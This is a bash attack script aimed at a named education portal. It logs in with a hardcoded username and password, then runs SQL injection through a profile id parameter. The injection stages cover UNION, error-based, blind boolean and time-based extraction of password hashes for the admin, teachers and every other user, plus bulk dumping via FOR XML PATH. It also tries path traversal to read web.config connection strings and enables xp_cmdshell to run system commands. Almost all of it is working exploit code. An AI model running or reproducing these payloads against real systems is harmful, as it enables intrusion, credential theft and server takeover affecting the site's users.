#!/bin/bash

BASE_URL="https://portal.cloudcampus24.com"
USERNAME="DHA570292@dcc"
PASSWORD="Byazid129"
COOKIE_FILE="auth_cookies.txt"
OUTPUT_FILE="database_extraction_results.txt"

echo "========================================" | tee "$OUTPUT_FILE"
echo "SQL Server Database Credential Extraction" | tee -a "$OUTPUT_FILE"
echo "Target: $BASE_URL" | tee -a "$OUTPUT_FILE"
echo "SQL Server Version: Attempting to detect" | tee -a "$OUTPUT_FILE"
echo "Date: $(date)" | tee -a "$OUTPUT_FILE"
echo "========================================" | tee -a "$OUTPUT_FILE"

# Login
echo -e "\n[+] Logging in..." | tee -a "$OUTPUT_FILE"
LOGIN_RESPONSE=$(curl -s -c "$COOKIE_FILE" "${BASE_URL}/UserAuth/Login")
CSRF_TOKEN=$(echo "$LOGIN_RESPONSE" | grep -oP '__RequestVerificationToken" type="hidden" value="\K[^"]+' | head -1)

curl -s -b "$COOKIE_FILE" -c "$COOKIE_FILE" \
  -X POST "${BASE_URL}/UserAuth/Login" \
  -d "UserName=${USERNAME}&Password=${PASSWORD}&__RequestVerificationToken=${CSRF_TOKEN}" \
  > /dev/null

echo "[+] Authenticated" | tee -a "$OUTPUT_FILE"

# ============================================
# 1. UNION-BASED SQL INJECTION FOR CREDENTIALS
# ============================================
echo -e "\n[1] UNION-Based SQL Injection - Credential Extraction" | tee -a "$OUTPUT_FILE"
echo "======================================================" | tee -a "$OUTPUT_FILE"

# Determine number of columns first
echo "[*] Determining column count..." | tee -a "$OUTPUT_FILE"

for cols in {1..20}; do
    null_string=$(printf "NULL,%.0s" $(seq 1 $cols) | sed 's/,$//')

    payload="' UNION SELECT ${null_string}--"
    test_id="DHA570292@dcc${payload}"

    RESPONSE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=${test_id}")

    # If no error and profile shows, we found the column count
    if echo "$RESPONSE" | grep -q "DHA570292" && ! echo "$RESPONSE" | grep -qi "error"; then
        echo "[+] Column count detected: $cols" | tee -a "$OUTPUT_FILE"
        COL_COUNT=$cols
        break
    fi
done

if [ -n "$COL_COUNT" ]; then
    echo "[*] Attempting credential extraction with $COL_COUNT columns..." | tee -a "$OUTPUT_FILE"

    # Build UNION payload to extract credentials
    # We'll try to extract: UserName, PasswordHash, Email from AspNetUsers

    extraction_payloads=(
        "' UNION SELECT UserName,PasswordHash,Email,$(printf "NULL,%.0s" $(seq 4 $COL_COUNT) | sed 's/,$//')FROM AspNetUsers WHERE UserName='Admin@dcc'--"
        "' UNION SELECT UserName,PasswordHash,Email,$(printf "NULL,%.0s" $(seq 4 $COL_COUNT) | sed 's/,$//')FROM AspNetUsers WHERE UserName LIKE 'TEACHER%'--"
        "' UNION SELECT UserName,PasswordHash,Email,$(printf "NULL,%.0s" $(seq 4 $COL_COUNT) | sed 's/,$//')FROM AspNetUsers WHERE UserName LIKE 'FAC%'--"
        "' UNION SELECT TOP 10 UserName,PasswordHash,Email,$(printf "NULL,%.0s" $(seq 4 $COL_COUNT) | sed 's/,$//')FROM AspNetUsers--"
    )

    for payload in "${extraction_payloads[@]}"; do
        echo "[*] Testing: ${payload:0:80}..." | tee -a "$OUTPUT_FILE"

        test_id="DHA570292@dcc${payload}"
        RESPONSE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=${test_id}")

        # Look for hash patterns (ASP.NET Identity hashes are base64)
        HASHES=$(echo "$RESPONSE" | grep -oP '[A-Za-z0-9+/]{60,}={0,2}')

        if [ -n "$HASHES" ]; then
            echo "[!] *** POSSIBLE PASSWORD HASHES FOUND! ***" | tee -a "$OUTPUT_FILE"
            echo "$HASHES" | tee -a "$OUTPUT_FILE"
            echo "$HASHES" >> "extracted_hashes.txt"
        fi

        # Look for email patterns
        EMAILS=$(echo "$RESPONSE" | grep -oP '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}')

        if [ -n "$EMAILS" ]; then
            echo "[*] Emails found: $EMAILS" | tee -a "$OUTPUT_FILE"
        fi
    done
fi

# ============================================
# 2. ERROR-BASED SQL INJECTION WITH CAST
# ============================================
echo -e "\n[2] Error-Based SQL Injection - Force Data Leakage" | tee -a "$OUTPUT_FILE"
echo "===================================================" | tee -a "$OUTPUT_FILE"

error_payloads=(
    "' AND 1=CAST((SELECT TOP 1 UserName+':'+PasswordHash FROM AspNetUsers WHERE UserName='Admin@dcc') AS INT)--"
    "' AND 1=CAST((SELECT TOP 1 UserName FROM AspNetUsers WHERE UserName='Admin@dcc') AS INT)--"
    "' AND 1=CAST((SELECT TOP 1 PasswordHash FROM AspNetUsers WHERE UserName='Admin@dcc') AS INT)--"
    "' AND 1=CAST((SELECT TOP 1 Email FROM AspNetUsers WHERE UserName='Admin@dcc') AS INT)--"
    "' AND 1=CONVERT(INT,(SELECT TOP 1 PasswordHash FROM AspNetUsers WHERE UserName='Admin@dcc'))--"
    "' AND 1=CONVERT(INT,(SELECT TOP 1 UserName+':'+Email FROM AspNetUsers WHERE UserName LIKE 'TEACHER%'))--"
)

for payload in "${error_payloads[@]}"; do
    echo "[*] Testing: ${payload:0:70}..." | tee -a "$OUTPUT_FILE"

    test_id="DHA570292@dcc${payload}"
    RESPONSE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=${test_id}")

    # Look for SQL error messages that leak data
    if echo "$RESPONSE" | grep -iE "Conversion failed|varchar|nvarchar"; then
        echo "[!] SQL ERROR WITH POTENTIAL DATA LEAK!" | tee -a "$OUTPUT_FILE"

        # Extract data from error message
        DATA=$(echo "$RESPONSE" | grep -oP "value '[^']+'" | cut -d"'" -f2)

        if [ -n "$DATA" ]; then
            echo "[!] EXTRACTED DATA: $DATA" | tee -a "$OUTPUT_FILE"
            echo "$DATA" >> "sql_leaked_data.txt"
        fi

        # Look for password hashes in errors
        if echo "$RESPONSE" | grep -oP '[A-Za-z0-9+/]{60,}={0,2}'; then
            echo "[!] *** PASSWORD HASH IN ERROR MESSAGE! ***" | tee -a "$OUTPUT_FILE"
            echo "$RESPONSE" | grep -oP '[A-Za-z0-9+/]{60,}={0,2}' | tee -a "$OUTPUT_FILE"
            echo "$RESPONSE" | grep -oP '[A-Za-z0-9+/]{60,}={0,2}' >> "extracted_hashes.txt"
        fi
    fi
done

# ============================================
# 3. SUBSTRING EXTRACTION - CHARACTER BY CHARACTER
# ============================================
echo -e "\n[3] Character-by-Character Password Hash Extraction" | tee -a "$OUTPUT_FILE"
echo "====================================================" | tee -a "$OUTPUT_FILE"

echo "[*] Extracting Admin@dcc password hash..." | tee -a "$OUTPUT_FILE"

ADMIN_HASH=""
MAX_LENGTH=100  # ASP.NET hashes are typically 84-88 chars

for position in $(seq 1 20); do  # Extract first 20 characters for demo
    echo -n "[*] Position $position: " | tee -a "$OUTPUT_FILE"

    # Try all possible base64 characters
    for char in {A..Z} {a..z} {0..9} + / =; do
        payload="' AND SUBSTRING((SELECT PasswordHash FROM AspNetUsers WHERE UserName='Admin@dcc'),${position},1)='${char}'--"

        test_id="DHA570292@dcc${payload}"
        RESPONSE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=${test_id}")

        # If profile shows, the character matched
        if echo "$RESPONSE" | grep -q "DHA570292"; then
            ADMIN_HASH="${ADMIN_HASH}${char}"
            echo "$char" | tee -a "$OUTPUT_FILE"
            break
        fi
    done

    # If no character found, we've reached the end
    if [ ${#ADMIN_HASH} -ne $position ]; then
        echo "END" | tee -a "$OUTPUT_FILE"
        break
    fi
done

if [ -n "$ADMIN_HASH" ]; then
    echo "[!] *** ADMIN PASSWORD HASH (PARTIAL): $ADMIN_HASH ***" | tee -a "$OUTPUT_FILE"
    echo "Admin@dcc:$ADMIN_HASH" >> "extracted_hashes.txt"
fi

# ============================================
# 4. EXTRACT ALL USERNAMES AND HASHES
# ============================================
echo -e "\n[4] Extracting All User Credentials" | tee -a "$OUTPUT_FILE"
echo "====================================" | tee -a "$OUTPUT_FILE"

# Use ROW_NUMBER to iterate through all users
for row_num in {1..50}; do
    echo "[*] Extracting user $row_num..." | tee -a "$OUTPUT_FILE"

    # Extract username
    username_payload="' AND (SELECT UserName FROM (SELECT ROW_NUMBER() OVER (ORDER BY UserName) AS RowNum, UserName FROM AspNetUsers) AS T WHERE RowNum=${row_num})='test'--"

    # Try to leak username via error
    username_error="' AND 1=CAST((SELECT UserName FROM (SELECT ROW_NUMBER() OVER (ORDER BY UserName) AS RowNum, UserName FROM AspNetUsers) AS T WHERE RowNum=${row_num}) AS INT)--"

    test_id="DHA570292@dcc${username_error}"
    RESPONSE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=${test_id}")

    if echo "$RESPONSE" | grep -iE "Conversion failed|varchar"; then
        USERNAME_FOUND=$(echo "$RESPONSE" | grep -oP "value '[^']+'" | cut -d"'" -f2)

        if [ -n "$USERNAME_FOUND" ]; then
            echo "[+] Found username: $USERNAME_FOUND" | tee -a "$OUTPUT_FILE"

            # Now extract hash for this user
            hash_error="' AND 1=CAST((SELECT PasswordHash FROM AspNetUsers WHERE UserName='${USERNAME_FOUND}') AS VARCHAR(8000))--"

            test_id="DHA570292@dcc${hash_error}"
            HASH_RESPONSE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=${test_id}")

            HASH_FOUND=$(echo "$HASH_RESPONSE" | grep -oP '[A-Za-z0-9+/]{60,}={0,2}')

            if [ -n "$HASH_FOUND" ]; then
                echo "[!] *** CREDENTIAL FOUND! ***" | tee -a "$OUTPUT_FILE"
                echo "[!] Username: $USERNAME_FOUND" | tee -a "$OUTPUT_FILE"
                echo "[!] Hash: $HASH_FOUND" | tee -a "$OUTPUT_FILE"
                echo "$USERNAME_FOUND:$HASH_FOUND" >> "all_credentials.txt"
            fi
        fi
    else
        # No more users
        break
    fi
done

# ============================================
# 5. TIME-BASED BLIND EXTRACTION (LAST RESORT)
# ============================================
echo -e "\n[5] Time-Based Blind SQL Injection Extraction" | tee -a "$OUTPUT_FILE"
echo "==============================================" | tee -a "$OUTPUT_FILE"

echo "[*] Extracting first character of admin hash using timing..." | tee -a "$OUTPUT_FILE"

HASH_CHAR=""

for char_code in {65..90} {97..122} {48..57}; do  # A-Z, a-z, 0-9
    char=$(printf "\\$(printf '%03o' "$char_code")")

    payload="'; IF ASCII(SUBSTRING((SELECT PasswordHash FROM AspNetUsers WHERE UserName='Admin@dcc'),1,1))=${char_code} WAITFOR DELAY '00:00:03'--"

    test_id="DHA570292@dcc${payload}"

    START=$(date +%s%3N)
    curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=${test_id}" > /dev/null
    END=$(date +%s%3N)

    DURATION=$((END - START))

    if [ $DURATION -gt 2500 ]; then
        echo "[+] First character of hash: $char (ASCII: $char_code)" | tee -a "$OUTPUT_FILE"
        HASH_CHAR="$char"
        break
    fi
done

# ============================================
# 6. EXTRACT DATABASE CONNECTION STRING
# ============================================
echo -e "\n[6] Attempting to Extract Connection String" | tee -a "$OUTPUT_FILE"
echo "=============================================" | tee -a "$OUTPUT_FILE"

# Try to access web.config via various methods
webconfig_attempts=(
    "/web.config"
    "/../web.config"
    "/../../web.config"
    "/%2e%2e/web.config"
    "/web.config~"
    "/web.config.bak"
    "/web.config.old"
    "/Web.config"
)

for attempt in "${webconfig_attempts[@]}"; do
    echo "[*] Trying: $attempt" | tee -a "$OUTPUT_FILE"

    RESPONSE=$(curl -s "${BASE_URL}${attempt}")
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "${BASE_URL}${attempt}")

    echo "Status: $STATUS" | tee -a "$OUTPUT_FILE"

    if [ "$STATUS" = "200" ] && echo "$RESPONSE" | grep -qi "connectionStrings"; then
        echo "[!] *** WEB.CONFIG ACCESSIBLE! ***" | tee -a "$OUTPUT_FILE"
        echo "$RESPONSE" | tee -a "$OUTPUT_FILE"

        # Extract connection strings
        CONN_STRING=$(echo "$RESPONSE" | grep -oP 'connectionString="[^"]+' | cut -d'"' -f2)

        if [ -n "$CONN_STRING" ]; then
            echo "[!] *** CONNECTION STRING FOUND! ***" | tee -a "$OUTPUT_FILE"
            echo "$CONN_STRING" | tee -a "$OUTPUT_FILE"

            # Extract server, database, username, password
            DB_SERVER=$(echo "$CONN_STRING" | grep -oP 'Server=[^;]+' | cut -d'=' -f2)
            DB_NAME=$(echo "$CONN_STRING" | grep -oP 'Database=[^;]+' | cut -d'=' -f2)
            DB_USER=$(echo "$CONN_STRING" | grep -oP 'User Id=[^;]+' | cut -d'=' -f2)
            DB_PASS=$(echo "$CONN_STRING" | grep -oP 'Password=[^;]+' | cut -d'=' -f2)

            echo "[!] DB Server: $DB_SERVER" | tee -a "$OUTPUT_FILE"
            echo "[!] DB Name: $DB_NAME" | tee -a "$OUTPUT_FILE"
            echo "[!] DB User: $DB_USER" | tee -a "$OUTPUT_FILE"
            echo "[!] DB Password: $DB_PASS" | tee -a "$OUTPUT_FILE"

            echo "Server=$DB_SERVER;Database=$DB_NAME;User=$DB_USER;Password=$DB_PASS" >> "db_connection.txt"
        fi
    fi
done

# ============================================
# 7. EXPLOIT SQL SERVER XP_CMDSHELL
# ============================================
echo -e "\n[7] Attempting xp_cmdshell Exploitation" | tee -a "$OUTPUT_FILE"
echo "=========================================" | tee -a "$OUTPUT_FILE"

xp_payloads=(
    "'; EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; EXEC xp_cmdshell 'whoami'--"
    "'; EXEC xp_cmdshell 'type C:\inetpub\wwwroot\web.config'--"
    "'; EXEC xp_cmdshell 'dir C:\'--"
)

for payload in "${xp_payloads[@]}"; do
    echo "[*] Testing xp_cmdshell: ${payload:0:60}..." | tee -a "$OUTPUT_FILE"

    test_id="DHA570292@dcc${payload}"
    RESPONSE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=${test_id}")

    # Look for command output
    if echo "$RESPONSE" | grep -iE "IIS APPPOOL|NT AUTHORITY|volume|directory"; then
        echo "[!] *** XP_CMDSHELL EXECUTED! ***" | tee -a "$OUTPUT_FILE"
        echo "$RESPONSE" | tee -a "$OUTPUT_FILE"
    fi
done

# ============================================
# 8. BULK DATA EXTRACTION VIA FOR XML PATH
# ============================================
echo -e "\n[8] Bulk Credential Extraction via FOR XML PATH" | tee -a "$OUTPUT_FILE"
echo "================================================" | tee -a "$OUTPUT_FILE"

xml_payload="' UNION SELECT NULL,(SELECT UserName+':'+PasswordHash+CHAR(10) FROM AspNetUsers FOR XML PATH('')),NULL,NULL,NULL--"

test_id="DHA570292@dcc${xml_payload}"
RESPONSE=$(curl -s -b "$COOKIE_FILE" "${BASE_URL}/UserProfile/ProfileFull?id=${test_id}")

# Look for credentials in XML format
CREDS=$(echo "$RESPONSE" | grep -oP '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+:[A-Za-z0-9+/]{60,}={0,2}')

if [ -n "$CREDS" ]; then
    echo "[!] *** BULK CREDENTIALS EXTRACTED! ***" | tee -a "$OUTPUT_FILE"
    echo "$CREDS" | tee -a "$OUTPUT_FILE"
    echo "$CREDS" >> "all_credentials.txt"
fi

echo -e "\n========================================" | tee -a "$OUTPUT_FILE"
echo "Database Credential Extraction Complete" | tee -a "$OUTPUT_FILE"
echo "Check these files for results:" | tee -a "$OUTPUT_FILE"
echo "  - extracted_hashes.txt" | tee -a "$OUTPUT_FILE"
echo "  - all_credentials.txt" | tee -a "$OUTPUT_FILE"
echo "  - sql_leaked_data.txt" | tee -a "$OUTPUT_FILE"
echo "  - db_connection.txt" | tee -a "$OUTPUT_FILE"
echo "========================================" | tee -a "$OUTPUT_FILE"
